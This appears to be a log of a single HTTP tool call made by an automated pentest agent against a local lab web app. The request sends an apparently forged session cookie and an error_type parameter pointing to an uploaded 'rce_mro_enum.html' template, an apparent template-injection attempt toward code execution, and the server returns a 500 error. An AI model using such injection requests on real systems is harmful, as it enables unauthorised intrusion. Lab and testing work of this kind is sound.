# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Call ID**: 3EL9mB2ojnsIF4TOW5GAGJyvUB6

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4'
https: auto
keyword: warning
method: GET
query-params: error_type=images/rce_mro_enum.html&error_message=test
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32788/error
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32788/error)
[info] request packet (303 bytes):
GET /error?error_type=images%2Frce_mro_enum.html&error_message=test HTTP/1.1
Host: 127.0.0.1:32788
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4


[info] remote 127.0.0.1:32788 is open
[info] dns: 168ns, connect: 156.432µs, server: 3.55749ms, total: 4.068528ms
[info] response: HTTP/1.1 500 INTERNAL SERVER ERROR (body size: 265)
[info] request packet [size:303] saved to /home/djx/yakit-projects/temp/http-request-2066499497.txt
[info] response packet [size:516] saved to /home/djx/yakit-projects/temp/http-response-2314067135.txt
[info] response packet (516 bytes):
HTTP/1.1 500 INTERNAL SERVER ERROR
Date: Thu, 28 May 2026 05:45:38 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Type: text/html; charset=utf-8
Content-Length: 265

<!doctype html>
<html lang=en>
<title>500 Internal Server Error</title>
<h1>Internal Server Error</h1>
<p>The server encountered an internal error and was unable to complete your request. Either the server is overloaded or there is an error in the application.</p>

[info] searching keyword pattern: warning
``````````

## STDERR

(empty)
